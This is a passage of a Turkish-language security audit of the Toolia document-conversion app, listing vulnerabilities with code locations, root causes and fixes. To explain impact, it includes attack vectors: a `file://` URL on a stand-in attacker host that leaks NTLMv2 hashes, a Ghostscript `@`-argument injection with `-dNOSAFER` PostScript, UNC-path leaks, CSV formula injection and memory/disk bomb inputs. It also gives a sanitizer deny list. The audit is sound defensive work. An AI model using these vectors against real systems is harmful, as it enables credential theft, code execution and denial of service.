  2. `file_url_path()` içinde `url2pathname` sonucunu kontrol edip `\\` veya `//` ile başlayan / UNC `drive` taşıyan yolları reddedin (Windows'ta yerel sürücü harfi `^[A-Za-z]:$` şartı); `is_remote_file_url()` bunu yansıtsın.
  3. `render.py:205-208`'de bozuk `src` üzerinde `.resolve()` çağırmak yerine `{p.as_uri() for p in images}` kümesiyle eşleştirin.

---

### G-05 [YÜKSEK] — Başsız Tarayıcıda `page.route()` Yerine `context.route()` Eksikliği (Popup Atlatması) ve DNS Engeli

- **Konum:** `src/toolia/convert/browser.py:24-33`, `168-193`; `src/toolia/convert/html.py:85-95`
- **Kök neden:** `new_offline_page()`, ağ/dosya filtresini `context.route` yerine yalnızca `page.route` üzerine kuruyor. JS'nin açık olduğu `print_html` akışında `window.open("file://saldirgan/p/x")` veya `<a target="_blank">` aynı `BrowserContext` içinde `route` dinleyicisi **olmayan** yeni bir sayfa açar; `file://` SMB trafiği ölü HTTP vekilini de atladığından dışarıya doğrudan SMB/NTLMv2 çıkar. Ayrıca `blob:` worker'ları ve `<link rel="dns-prefetch">` için `--host-resolver-rules` / `--dns-prefetch-disable` eksiktir.
- **Nasıl kapatılır:** `page.route("**/*", route)` yerine **`context.route("**/*", route)`** kullanın; ilk sayfa açıldıktan sonra `context.on("page", lambda p: p.close())` ile açılır pencereleri kapatın; `OFFLINE_ARGS`'a `--host-resolver-rules=MAP * ~NOTFOUND , EXCLUDE 127.0.0.1` ve `--dns-prefetch-disable` ekleyin.

---

### G-06 [YÜKSEK] — Markdown Önizlemede Temizlenmemiş Ham HTML + `allow-same-origin` ve CSP'siz `--html` Çıktısı

- **Konum:** `web/src/components/PreviewFrame.tsx:26-28, 60`, `src/toolia/convert/markdown/parser.py:231-232`, `src/toolia/convert/markdown/document.py:246-253, 304-325`, `src/toolia/convert/markdown/render.py:185-187`
- **Kök neden ve etki:**
  1. `MarkdownIt("commonmark", {"html": True})` hiçbir HTML temizliği yapmaz; `PreviewFrame.tsx:60` ise `sandbox="allow-scripts allow-same-origin"` kullandığı için iframe Toolia arayüzüyle aynı kökeni paylaşır (derinlemesine savunma yok: herhangi bir CSP atlatması doğrudan Toolia yerel API'lerine ve `G-01` üzerinden RCE'ye ulaşır).
  2. CSP `<meta http-equiv="refresh" content="0;url=https://...">` ve `<link rel="dns-prefetch">` etiketlerini **engellemez**: güvenilmeyen bir `.md` önizlendiğinde gerçek tarayıcı otomatik olarak dış sunucuya gider (çevrimdışı vaadini bozar ve aktif dış sayfa yükler).
  3. `preview_csp` içindeki `img-src 'self' data:` nedeniyle `<img src="/api/update">` veya `<img src="/api/engines?refresh=true">` oturumlu olarak aynı kökene istek atar (`/api/update` kullanıcı onayı olmadan GitHub'a çıkar).
  4. `toolia md --html` (`render.py:185-187`) HTML'i `csp=None, nonce=None` ile yazar; çıktı tarayıcıda açıldığında not içindeki `<script>` çalışır.
- **Nasıl kapatılır:**
  1. Sunucu tarafında sıkı izin listeli bir HTML temizleyici (`nh3`) ile yalnız güvenli belge etiketlerini bırakıp `<script>`, `<meta>`, `<link>`, `<base>`, `<iframe>`, `<object>`, `<embed>`, `<form>`, `<style>`, `on*` özniteliklerini ve `javascript:`/`vbscript:` URL'lerini kaldırın.
  2. `PreviewFrame.tsx`'ten `allow-same-origin` kaldırın (`sandbox="allow-scripts"`); gövde ve kaydırma güncellemesini `window.postMessage` (`e.source === frame.contentWindow` kontrolüyle) üzerinden yapın.
  3. `preview_csp`'de `img-src`'yi `'self'` yerine `{origin}/api/md/asset/ data:` ile sınırlayın.
  4. `--html` çıktısında da `print_csp(nonce)` veya temizlenmiş HTML kullanın.

---

### G-07 [YÜKSEK] — OCR Alt Sürecinde CWD Python Modül Kaçırma (RCE)

- **Konum:** `src/toolia/core/ocr.py:126-132`, `159-161`
- **Mevcut kod:**
  ```python
  with proc.spawn([sys.executable, "-m", "toolia.core._ocr_run", json.dumps(args)],
                  stdout=subprocess.DEVNULL, stderr=subprocess.PIPE,
                  env=_env([tesseract, ghostscript])) as child:
  ```
- **Kök neden ve etki:** Python 3.11'de `-P` (`PYTHONSAFEPATH=1`) olmadan `python -m <modül>` çağrısı `os.getcwd()` dizinini `sys.path[0]` başına koyar. `cwd=tmp` de verilmediği için `İndirilenler` gibi güvenilmeyen bir klasörden `toolia ocr` veya `toolia serve` çalıştırıldığında oraya bırakılmış `ocrmypdf.py` / `PIL.py` / `pluggy.py` dosyaları doğrudan yürütülür (RCE). Ayrıca `OCRmyPDF` içinde `shutil.which` çağrıları Windows/Python 3.11'de CWD'ye bakabilir.
- **Nasıl kapatılır:** `"-P"` bayrağını ekleyin (`[sys.executable, "-P", "-m", ...]`), ortamda `env["PYTHONSAFEPATH"] = "1"` set edin ve `proc.spawn(..., cwd=tmp)` geçin.

---

### G-08 [YÜKSEK] — `core/compress.py`'de Ghostscript `@dosya` / `-bayrak` Enjeksiyonu

- **Konum:** `src/toolia/core/compress.py:117-121`, `src/toolia/cli.py:846`
- **Mevcut kod:**
  ```python
  args = [gs, "-sDEVICE=pdfwrite", "-dCompatibilityLevel=1.6", "-dPDFSETTINGS=/ebook",
          "-dNOPAUSE", "-dBATCH", "-dSAFER", f"-sOutputFile={out}", str(src)]
  ```
- **Kök neden ve etki:** `str(src)` çözülmeden (`.resolve()`) ve `"-f"` olmadan geçiriliyor. CLI'dan `toolia sikistir --seviye guclu @payload.pdf` çalıştırıldığında Ghostscript `@` ile başlayan argümanı **seçenek yanıt dosyası** olarak okur; içinde geçerli `%PDF-` başlığıyla birlikte `-dNOSAFER` ve `-c` PostScript kodu taşıyan bir dosya keyfi dosya okuma/yazma veya komut çalıştırmaya yol açabilir. Ayrıca `out` yolunda `%` (ör. kullanıcı adında) varsa `-sOutputFile=` bunu biçim belirteci sanır.
- **Nasıl kapatılır:** `src`'yi `Path(tmp) / "girdi.pdf"` olarak kopyalayın veya `"-f", str(src.resolve())` kullanın; `-sOutputFile` için `cwd=tmp` ve göreli `gs.pdf` adı kullanın.

---

### G-09 [YÜKSEK] — Windows `PATHEXT` `.bat`/`.cmd` Enjeksiyonu & Tam Yolsuz Sistem İkilileri (CWD Kaçırma)

- **Konum:** `src/toolia/engines.py:156-176`; `src/toolia/native.py:109, 160`; `src/toolia/kurulum.py:88, 142, 547`; `src/toolia/desktop.py:198`; `paket/derle.py:207`
- **Kök neden ve etki:**
  1. `engines.find_on_path()` Windows'ta `PATHEXT` üzerinden `.bat`/`.cmd` sarmalayıcılarını da döndürüyor. `subprocess.Popen([bat, ...])` bunu gizlice `cmd.exe /c` üzerinden yürüttüğü için argümanlardaki `&`, `^`, `%`, `!`, `|` karakterleri komut enjeksiyonuna (CVE-2024-24576 / BatBadBut sınıfı) dönüşür.
  2. `powershell.exe`, `explorer.exe`, `cmd`, `ie4uinit.exe` tam yolsuz çağrılıyor; Windows `CreateProcessW` `System32`'den önce **çalışma klasörünü (CWD)** arar.
- **Nasıl kapatılır:** Windows'ta `find_on_path()` uzantılarını yalnız `[".com", ".exe"]` ile sınırlandırın; sistem ikililerini `Path(os.environ.get("SystemRoot", r"C:\Windows"))` altından tam yolla (`System32\WindowsPowerShell\v1.0\powershell.exe`, `explorer.exe`, `System32\cmd.exe`, `System32\ie4uinit.exe`) çözün.

---

### G-10 [YÜKSEK] — `POST /api/pick-folder` ve `PUT /api/settings` (`vault_path`) Üzerinden UNC/SMB Sızıntısı

- **Konum:** `src/toolia/native.py:37`, `src/toolia/api/routes_settings.py:86-102`
- **Kök neden ve etki:** İki uç da `\\sunucu\paylasim`, `//sunucu/paylasim` veya `\\?\UNC\...` yollarını reddetmeden `Test-Path` ve `Path.is_dir()` çağırarak dışarı SMB (TCP 445) / WebDAV bağlantısı açar ve Windows NTLMv2 özetini sızdırır.
- **Nasıl kapatılır:** Dosya sistemine dokunmadan önce UNC yollarını reddedin (Windows'ta yerel sürücü harfi `^[A-Za-z]:\\` ve `\\?\UNC\` reddi).

---

### G-11 [YÜKSEK] — LAN Modunda Şablonlar (`/api/md/snippets`) Erişim Kontrolü Eksikliği

- **Konum:** `src/toolia/api/routes_snippets.py:32-55`, `src/toolia/snippets.py:84-173`
- **Kök neden ve etki:** `SnippetStore`'da `access.can_see`/sahip yalıtımı yok. Eşleşmiş herhangi bir LAN cihazı (veya Wi-Fi'de şifresiz HTTP çerezini dinleyen saldırgan) ana bilgisayarın tüm şablonlarını okuyabilir, kalıcı olarak silebilir, zararlı Markdown/HTML/UNC bağlantısıyla üzerine yazabilir (ana bilgisayar kullanıcısı eklediğinde kasa yetkisiyle çalışır) ve `"folder"` alanında kullanıcı adı dahil tam host yolunu görür.
- **Nasıl kapatılır:** `/api/md/snippets` uçlarını `require_local` ile yerele kısıtlayın veya cihaz şablonlarını `sablonlar/_devices/<owner>/` altına yalıtıp cihaz yanıtlarından `"folder"` alanını çıkarın.

---

### G-12 [YÜKSEK] — LibreOffice Ağ Vekil Yalıtımı (Ölü Proxy) ve `WriterWeb` Sertleştirme Eksikliği

- **Konum:** `src/toolia/convert/office.py:103-156`
- **Kök neden ve etki:** `_run_soffice()` ne `registrymodifications.xcu` içinde ne de süreç ortamında (`HTTP_PROXY`/`HTTPS_PROXY`) ölü proxy tanımlıyor; `HARDENING` listesinde `/org.openoffice.Office.WriterWeb/Content/Update/Link` (HTML-kılıklı `.doc`/`.xls`/`.rtf` için) yok. Herhangi bir LibreOffice filtre açığı veya eski sürüm farkı `127.0.0.1`, LAN ve internete serbestçe erişebilir.
- **Nasıl kapatılır:** `harden_profile()` içine `/org.openoffice.Inet/Settings` (`ooInetProxyType=2`, `ooInetHTTPProxyName="127.0.0.1"`, `ooInetHTTPProxyPort=9`, `ooInetHTTPSProxyName="127.0.0.1"`, `ooInetHTTPSProxyPort=9`, `ooInetNoProxy=""`) ve `/org.openoffice.Office.WriterWeb/Content/Update/Link=2` ekleyin; `_run_soffice()` ortamına da ölü proxy değişkenleri verin.

---

### G-13 [YÜKSEK] — Paketleme ve Tedarik Zinciri Zafiyetleri (`paket/derle.py`)

- **Konum:** `paket/derle.py:39-40`, `190-228`, `302-309`, `328-333`
- **Kök neden ve etki:**
  1. Windows paketi artık ikili güvenlik yaması almayan **CPython 3.11.9** (Nisan 2024) ve eski OpenSSL ile dağıtılıyor.
  2. `fetch_python()` ZIP'in SHA-256 özetini yalnızca log'a yazıyor ama beklenen sabit özetle doğrulamıyor.
  3. `zf.extractall(py)` Zip Slip denetimsiz ve imza kontrolü öncesi açıyor; `check_signature()` yalnızca `python.exe`/`pythonw.exe`'yi doğrulayıp `python311.dll`, `libssl*.dll` ve `.pyd` dosyalarını kontrol etmiyor.
  4. Hem Windows hem Linux paket üretiminde `uv export --no-hashes` kullanılarak `uv.lock` SHA-256 bütünlük doğrulaması devre dışı bırakılmış.
- **Nasıl kapatılır:** Gömülü Python'u güncel desteklenen dala (3.12/3.13) yükseltin; ZIP için sabit SHA-256 doğrulaması + güvenli çıkarım + tüm `.exe`/`.dll`/`.pyd` Authenticode kontrolü ekleyin; `--no-hashes` kaldırıp `uv pip install --require-hashes` kullanın.

---

## Bölüm 3 — Orta ve Düşük Bulgular

### M-01 [ORTA-YÜKSEK] — API Disk Dolumu ve Bellek (OOM) DoS Vektörleri
1. **`GET /api/files/{file_id}/thumb/{page_num}` 15,5 GB OOM (`src/toolia/api/routes_files.py:175, 185-190`):** Yalnızca genişlik `w` sınırlı (`100..600`); `1 pt × 14.400 pt` boyutlu 1 KB'lık PDF `w=600` ile `600 × 8.640.000` RGB pixmap (~15,5 GB) ayırıp sunucuyu çökertir. **Çözüm:** `scale = min(w / rect.width, max_h / rect.height)` (ör. `max_h = 2400`) ve toplam piksel üst sınırı koyun.
2. **`ImageOp` 320 GB OOM (`src/toolia/core/content.py:282-285`):** `keep_aspect=False` ile `rect=[0, 0, 40000, 0.5]` verildiğinde `w = max(work.width, round(work.height * ratio))` 80.000.000 × 1.000 piksel ayırmaya çalışır. **Çözüm:** `w * h <= MAX_INSERT_PIXELS` sınırı uygulayıp kısa ekseni küçültün.
3. **`GET /api/zip` 1,2 TB Disk Dolumu (`src/toolia/api/routes_files.py:204-229`):** `ids` tekilleştirilmiyor, `ZIP_STORED` ile toplam boyut ve `space_problem()` kontrolü yok (1 GB'lık tek dosya 1.200 kez yazılabilir). **Çözüm:** `dict.fromkeys(file_ids)`, adet ve toplam bayt sınırı, `space_problem()`.
4. **`POST /api/signatures` 16 GB Disk Yazımı & ADS (`src/toolia/api/routes_content.py:44-59`):** 20 MB sınırı dosya tamamen kopyalandıktan **sonra** kontrol ediliyor (`RequestLimits` 16 GB'a kadar `multipart/` kabul ediyor); `Path(file.filename).suffix.lower()` temizlenmediği için `.png:ads` NTFS akışı / 500 hatası üretir. **Çözüm:** Parça parça okurken 20 MB'ı aşında kes, uzantıyı `RASTER_IMAGE_EXTS` beyaz listesiyle doğrula.
5. **Chunked yükleme & kalıcı LAN sabitleme (`src/toolia/api/limits.py:79-95`, `routes_files.py:138-140`):** `Transfer-Encoding: chunked` disk alanı ön kontrolünü atlar; LAN cihazı sınırsız dosya/imza sabitleyip (`pinned=True`) temizlikten ve cihaz iptalinden sonra bile diski dolu bırakabilir. **Çözüm:** `counted_receive` içinde periyodik `free_bytes()` kontrolü; LAN cihazı için kota ve sabitleme kısıtı.

### M-02 [ORTA] — Çekirdek, Dönüştürücü ve Kuyruk DoS Vektörleri
- **Sayfa aralığı çoğaltma (`src/toolia/core/ranges.py:53-93`, `layout.py:138, 353, 428`, `pages.py:459`):** `"*,*" * 500` ile 1.000 × sayfa sayısı kadar çıktı sayfası/dosyası üretilebilir. **Çözüm:** `parse_ranges`/`parse_range_groups` içinde `max_pages` (ör. `20_000`) ve `split` dosya sayısı üst sınırı koyun.
- **Resim & PDF pixmap bombaları (`src/toolia/core/images.py:58-78, 198`):** Çok kareli TIFF'te `n_frames` sınırı ve iptal denetimi yok; `DecompressionBombError` yalnızca `Image.open()` etrafında yakalanıyor (`img.seek()`/`exif_transpose()` açıkta); `extract_images()` içinde `pymupdf.Pixmap()` piksel sınırı yok. **Çözüm:** `n_frames` sınırı (ör. 500), kare döngüsünde `raise_if_cancelled()`, `seek`/`exif_transpose` hata yakalama ve `extract_images`'ta `MAX_RENDER_PIXELS` kontrolü.
- **Office zip/XML bombası (`src/toolia/convert/office.py:177-190, 636-668`):** `check_not_zip_bomb` başlık `file_size` değerine güveniyor ve `total > 1 GB` **ve** `ratio > 100` şartının ikisini birden arıyor; `requested_fonts` → `_read()` XML parçası başına 64 MB okuyor ama kümülatif sınır yok. **Çözüm:** `total > MAX_UNPACKED` **veya** `(total > 100 MB and ratio > MAX_RATIO)` reddi + `_read()` için toplam 16 MB bütçe.
- **LaTeX & `proc.run_lines` bellek/disk DoS (`src/toolia/convert/latex.py:55, 566-569, 882-911, 922, 947, 999`, `src/toolia/proc.py:187-216`):** `_read_log`, `_glossary_jobs`, `unsafe_bib_sources`, `_bib_errors`, `_aux_tools` sınırsız `.read_text()` çağırıyor; `proc.run_lines` sınırsız `Queue()` ve sınırsız `readline()` kullanıyor; `_glossary_jobs` `\@newglossary` kayıtlarını tekilleştirip sınırlamıyor; 15 dk boyunca `\loop\write` diski doldurabilir. **Çözüm:** Okumaları 8–16 MB ile sınırla (`.bcf` aşarsa fail-closed), `readline(65536)`, `Queue(maxsize=1024)`, en çok 20 sözlük/dizin işi ve klasör disk kotası bekçisi ekle.
- **OCR, `to_word`, kuyruk & model sınırları (`core/ocr.py:83, 100, 104`, `convert/to_word.py:65-147`, `jobs/manager.py:187-211`, `jobs/models.py`, `core/content.py:91, 101, 118, 160`, `routes_files.py:31`):** OCR zaman aşımı üst sınırı (ör. 2 saat), `deque(maxlen=200)` log ve `json.JSONDecodeError` yakalama; `pdf2docx` zaman aşımı; bekleyen iş ve tek yüklemedeki dosya sayısı üst sınırı; `models.py` `name`/`langs` `max_length`; `content.py` açılarında `allow_inf_nan=False`.

### M-03 [ORTA] — API, LAN ve Oturum Sertleştirmesi
- **Middleware sırası (`src/toolia/api/app.py:155-160`, `limits.py:57-85`):** `RequestLimits` en dışta olduğundan kimliksiz LAN istemcisi sahte büyük `Content-Length` ile `507` yanıtında sürücü harfi ve boş MB bilgisini güvenlik başlıkları olmadan öğrenebilir. **Çözüm:** `SecurityHeaders`, `TrustedHostMiddleware` ve `SessionGuard`'ı `RequestLimits` dışına taşıyın.
- **`PreviewAssets` sahip/kilit/anahtar paylaşımı (`src/toolia/api/routes_md.py:32-52, 87-93`, `app.py:168`):** `owner` kontrolü ve `threading.Lock` yok; LAN cihazı 2.000 ekli tek istekle host'un tüm önizleme önbelleğini boşaltabilir; `sessions.local` doğrudan HMAC anahtarı olarak yeniden kullanılıyor. **Çözüm:** Ayrı `secrets.token_bytes(32)` anahtarı, `Lock` ve `(path, owner)` + `access.can_see(owner)` denetimi.
- **`SessionGuard` & SSE (`src/toolia/api/security.py:182-222`, `routes_jobs.py:71-91`):** Değiştiren isteklerde `Origin` yoksa reddedilmeli; `Sec-Fetch-Site` kontrolüyle `same-site` (aynı makinedeki başka port, ör. `:3000`) engellenmeli; `events()` SSE döngüsünde `sessions.is_valid(...)` periyodik doğrulanmalı.
- **LAN bilgi ifşası & log taşması (`app.py:218-239`, `routes_settings.py:48-71, 167-173`):** LAN cihazı `/api/engines` ve `/api/settings`'te tüm host yollarını (`data_dir`, `vault_path`, `config_file`, motor yolları) görebiliyor; `?refresh=true` ile alt süreç başlatma DoS'u, `/api/update` ile dış GitHub isteği, `/api/client-error` ile sınırsız çok satırlı log taşması/döndürme yapabiliyor. **Çözüm:** Cihaz yanıtlarında host yollarını gizleyin; `/api/update` ve `?refresh=true`'yu `require_local` yapın; `/api/client-error`'u hız sınırıyla ve satır temizliğiyle koruyun.
- **`FileStore.delete()` derinlemesine savunma (`storage.py:338-341`, `routes_files.py:152-159`):** `delete()` kendi içinde `access.can_see` denetimi yapsın ve `in_use()` + silme işlemi `store._lock` içinde atomik olsun.

### M-04 [ORTA] — Diğer LaTeX Kenar Durumları
- **CLI yerinde derleme (`src/toolia/cli.py:597-607`, `latex.py:701, 756, 793`):** `toolia latex Downloads\dosya.tex` çalıştırıldığında `cwd = root = Downloads\` olur; güvenilmeyen `.tex` `Downloads` altındaki herhangi bir dosyanın üzerine yazabilir, `_convert_eps` ve `babel_shorthand_hint` tüm klasör ağacını tarar. **Çözüm:** Tek `.tex` dosyasında varsayılan olarak geçici klasörde derleyin (`--yerinde` opt-in olsun) ve `rglob` taramasını üst klasöre yaymayın.
- **XeLaTeX `xdvipdfmx` / `mgs.exe` (`src/toolia/convert/latex.py:771-772`):** XeLaTeX, Toolia'nın sürüm denetimli Ghostscript'ini (`MIN_GHOSTSCRIPT`) atlayıp MiKTeX'in `mgs.exe`'sini çağırır. **Çözüm:** `_convert_eps`'i XeLaTeX için de çalıştırın veya `mgs` sürümünü denetleyin.
- **Windows ayrılmış aygıt adları & çoklu ZIP oranı (`src/toolia/core/pdfio.py:117`, `src/toolia/convert/latex.py:91-93, 122, 161`):** `safe_filename()` `CON.foo.tex` adını kaçırıyor; `_check_part()` `"NUL .tex"` (nokta öncesi boşluk) adını kaçırıyor (`split(".", 1)[0].rstrip(" ").upper()` yapılmalı); 100 MB altı çoklu ZIP'ler veya `file_size=0` hilesi `MAX_ZIP_RATIO`'yu atlıyor (`ZipQuota` içinde toplam sıkıştırılmış/gerçek açılan oran takip edilmeli).

### M-05 [ORTA] — PDF Aktif İçerik Temizliği & CSV Formül Enjeksiyonu
- **Eksik `clean_metadata()` temizliği (`src/toolia/core/security.py:145-182`):** Yalnızca `/OpenAction` içindeki `/JavaScript`'i siliyor; `/Launch`, `/URI`, `/SubmitForm`, `/ImportData`, `/GoToR`, `/Next` zinciri, sayfa düzeyi `/AA`, annotation `/A`/`/AA`, `/Subtype /FileAttachment`, `AcroForm` eylemleri, `/Thumb` küçük resimleri ve XObject `/Metadata` akışları kalıyor. **Çözüm:** Tüm etkileşimli/dış eylemleri, dosya eklerini, sayfa `/AA`/`/Thumb` ve gömülü `/Metadata` akışlarını özyinelemeli temizleyin.
- **Office → CSV formül enjeksiyonu (`src/toolia/convert/office.py:334-338, 477-488`):** Türkçe Excel'de çift tıkla açılmak üzere üretilen `;` ayraçlı UTF-8+BOM `.csv`'de `=`, `+`, `-`, `@`, `\t`, `\r` ile başlayan metin hücreleri etkisizleştirilmiyor. **Çözüm:** `_finish_format()` içinde sayı olmayan formül başlangıçlarını `'` veya sekme ile etkisizleştirin (veya açık seçenek/uyarı koyun).

### M-06 [ORTA] — Kurulum Kaldırma Betiği, `baslat.bat` ve CI/CD
- **Kaldırma `.cmd` betiği (`src/toolia/kurulum.py:541-547`):** `%TEMP%\toolia-kaldir.cmd` sabit adını kullanıyor, `{target}` içindeki `%VAR%` çift tırnak içinde de genişliyor ve `mbcs` kodlaması Türkçe dışı Unicode yolları bozuyor. **Çözüm:** Tam yollu PowerShell + `$env:TOOLIA_REMOVE_DIR` ile `Remove-Item -LiteralPath` kullanın.
- **`baslat.bat` `%*` masaüstü kısayolu (`baslat.bat:39`, `kurulum/kisayollar.ps1:24`):** Geliştirici kurulumundaki `Toolia.lnk` hâlâ `%*` geçiren `baslat.bat`'ı hedefliyor; üstüne `&` içeren dosya sürüklenirse `cmd.exe` komutu çalışır. **Çözüm:** `kisayollar.ps1:24` kısayolunu doğrudan `$uv` / `python` hedefine yönlendirin.
- **Sabitlenmemiş GitHub Actions (`.github/workflows/ci.yml`):** Tüm `uses:` satırları (üçüncü parti `astral-sh/setup-uv@v5` dahil) değişken etiket kullanıyor. **Çözüm:** 40 karakterlik commit SHA'larına sabitleyin.

### D-01 [DÜŞÜK / BİLGİ] — Ek Sertleştirme Noktaları
- **`src/toolia/update.py:44`:** `data.get("html_url")` değerinin `https://github.com/CagriBurk/Toolia/releases/` ile başladığını doğrulayın; değilse `RELEASES_PAGE`'e düşün.
- **`src/toolia/kurulum.py:213-238`:** Linux `.desktop` üretiminde `Exec=` içindeki `%` karakterini `%%` olarak kaçırın ve `target`/`icon` içinde `\r`/`\n` reddedin.
- **`src/toolia/convert/latex.py:713`:** `_convert_eps` içinde `eps.parent` yolunun kendisi `%` içeriyorsa `tmp` yolu yine `%` taşır; `cwd=eps.parent` olduğu için göreli `f"toolia-eps-{i}.pdf"` adı kullanın.
- **`src/toolia/convert/latex.py:370-380, 554, 801-803, 946-958, 1047-1055` & `html.py:75-87`:** Hata/günlük iletilerinde ve `location.href` üzerinden host dosya yolu/kullanıcı adı ifşası.
- **`src/toolia/convert/markdown/document.py:208-211, 227`:** KaTeX seçeneklerine `maxSize: 20` ekleyin; `<a id="__sonuc">` DOM clobbering'ine karşı yerel/sembol veya sabit özellik kontrolü yapın.
- **`web/src/drafts.ts:28`:** Kaydedilmemiş Markdown taslakları `localStorage`'da düz metin saklanıyor (paylaşılan tarayıcı profilleri için not/temizle düğmesi veya `sessionStorage` değerlendirilebilir).
- **`src/toolia/desktop.py:109` & `src/toolia/settings.py:187`:** `type(p) is int and 1 <= p <= 65535` (bool reddi) ve TOML 1.0 temel dizelerinde `U+007F` kaçışı.

---

## Bölüm 4 — Sağlam Olduğu Doğrulanan Alanlar

- **LaTeX K1 (`makeglossaries-lite` / `latexmk`):** Tamamen kaldırılmış; sözlükler `.aux`'tan sıkı uzantı/ad doğrulamasıyla okunup `makeindex` kabuksuz çağrılıyor.
- **LaTeX `-no-shell-escape`, sihirli yorum ve `req.main`:** Motorlarda `-no-shell-escape` tutarlı; `% !TEX program` ilk 20 satır ve beyaz listeyle sınırlı (`TeX root`/`BIB program` yok sayılıyor); `req.main` yalnız `_tex_files(root)` ile eşleşiyor; ZIP sembolik bağları (`S_ISLNK`) atlanıyor; eski `main.pdf` koruması çalışıyor.
- **API `settings` & `engines` sınırı:** `SettingsBody` `extra="forbid"` kullanıyor; motor ikili yolları API'den yazılamıyor. `tex_to_pdf` ve `install_engine` hem rota hem çalışan katmanında LAN cihazlarına kapalı.
- **Oturum belirteçleri & çerezler:** 256-bit belirteç, 128-bit tek kullanımlık 10 dakikalık QR belirteci, sabit süreli karşılaştırma (`secrets.compare_digest`), `HttpOnly; SameSite=Strict`, OpenAPI/Swagger kapalı, CORS yok, `TrustedHostMiddleware` DNS rebinding'i kesiyor.
- **Ön yüz hijyeni:** `web/src` genelinde `dangerouslySetInnerHTML`, `eval`, `new Function`, `document.write`, `window.open` yok; PDF parolaları yalnız bellekte (`Map`) tutuluyor; yüklenen dosyalar `SANDBOX_CSP` + `nosniff` + `attachment` ile sunuluyor; SendTo kısayolları `cmd.exe`'yi atlıyor.
- **PDF şifreleme, Excel çıkışı ve süreç temizliği:** `core/security.py` AES-256 (`R=6`) kullanıyor; `to_excel.py` metinleri `inlineStr` yazıyor (`.xlsx` formül enjeksiyonu yok); `proc.py`'de `shell=True` yok ve süreç ağacı temizliği çalışıyor.

---

## Önerilen Kapatma Planı

### 1. Acil (RCE, Oturum Çalma, Kimliksiz NTLMv2 ve K3 Atlatması)
- [ ] **G-01:** `native.py`, `kurulum.py`, `paket/derle.py` PowerShell çağrılarını ortam değişkenine taşı + regresyon testi (`U+2019`).
- [ ] **G-02:** `desktop.py` `proxy_headers=False` + `native.py` `loopback_peer_is_same_user` fail-closed + Linux UID kontrolü.
- [ ] **G-03:** `app.py` SPA catch-all'da başlangıçta oluşturulan statik dosya sözlüğü (güvenilmeyen yolla dosya sistemi çağrısı yok).
- [ ] **L-01 & L-02:** `latex.py` `unsafe_bib_sources` gerçek XML ayrıştırıcı (fail-closed) + `_ref_targets`/`_engine_sources` sözdizimsel yerel yol bekçisi.

### 2. Kısa Vade (Çevrimdışı Vaadi & Alt Süreç Sertleştirmesi)
- [ ] **G-04, G-05, G-10:** `parser.py` `AssetResolver`, `browser.py` `file_url_path` + `context.route` + popup engeli + `--host-resolver-rules`, `render.py` URI eşleştirme, `routes_settings.py` UNC reddi.
- [ ] **G-07, G-08, G-09:** `core/ocr.py` `-P` + `cwd=tmp`, `core/compress.py` `-f` + `.resolve()`, `engines.py` `PATHEXT` yalnız `.com`/`.exe` + tam yollu Windows sistem ikilileri.
- [ ] **L-03, L-04, L-05, L-06:** `bibtex` `.aux` denetimi, `lualatex` `--nosocket` + sürüm denetimi, `_Runner.env` temizliği + TeX Live `openin_any=p`/`openout_any=p`/`shell_escape=f`, `biber` `--output-directory=.` + `--logfile`.

### 3. Orta Vade (Savunma Derinliği, DoS & Paketleme)
- [ ] **G-06:** Markdown HTML temizleyici (`nh3`) + `PreviewFrame` `allow-same-origin` kaldırma (`postMessage`) + `--html` CSP.
- [ ] **G-11, G-12, G-13:** LAN Snippets yalıtımı, LibreOffice ölü proxy, `paket/derle.py` `--require-hashes` + Python 3.12/3.13 + SHA-256 & tam imza doğrulaması.
- [ ] **M-01–M-06 & D-01:** OOM/disk DoS sınırları, middleware sırası, `PreviewAssets` kilit/sahip, `SessionGuard` `Sec-Fetch-Site` + SSE yeniden doğrulama, `clean_metadata()` genişletmesi, CSV formül koruması, kaldırma betiği, `kisayollar.ps1` ve CI SHA sabitlemesi.
